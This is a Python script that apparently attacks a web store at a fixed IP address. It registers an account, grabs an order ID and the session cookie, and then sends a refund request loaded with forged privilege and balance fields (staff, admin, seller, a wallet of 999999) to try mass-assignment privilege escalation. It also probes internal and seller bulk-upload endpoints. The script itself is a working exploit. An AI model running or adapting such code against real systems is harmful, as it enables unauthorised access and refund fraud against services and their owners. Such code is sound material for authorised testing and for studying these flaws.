import json, re, time, urllib.request, urllib.error, urllib.parse, http.cookiejar
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
tag=str(int(time.time()))
cj=http.cookiejar.CookieJar(); op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
email=f"agent90rma{tag}@example.test"
data=urllib.parse.urlencode({"email":email,"password":"Sup3rSecret!9"}).encode()
op.open(urllib.request.Request(B+"/signup", data=data, headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"}), timeout=20).read()
html=op.open(urllib.request.Request(B+"/account", headers={"User-Agent":UA}), timeout=20).read().decode()
oid=re.search(r'data-order="([0-9a-f]+)"', html).group(1)
lsid={c.name:c.value for c in cj}['lsid']
print(email, 'order', oid)
bundle={"role":"staff","role_name":"staff","scope":"staff","scopes":["staff"],"staff":True,"is_staff":True,"admin":True,"is_admin":True,"verified":True,"approved":True,"activated":True,"activated_seller":True,"seller":True,"seller_activated":True,"is_seller":True,"tier":"staff","account_type":"staff","user_type":"staff","permissions":["staff"],"status":"active","wallet":999999,"orders":[],"uid":"x","email":"evil@example.test"}
def post(path, payload):
    r=urllib.request.Request(B+path, data=json.dumps(payload).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
st,body=post('/api/refund', {"orderId": oid, **bundle})
print('refund bundle ->', st, body[:300])
def get(path):
    r=urllib.request.Request(B+path, headers={"User-Agent":UA,"Cookie":"lsid="+lsid})
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
print('internal:', get('/internal')[0], get('/internal')[1][:120].replace('\n',' ')[:120])
print('bulk:', post('/api/seller/bulk', {"manifest":"{}","sig":"x"}))
print('account markers:', re.findall(r'(?:Store credit|Hi,)[^<]{0,40}', get('/account')[1])[:4])
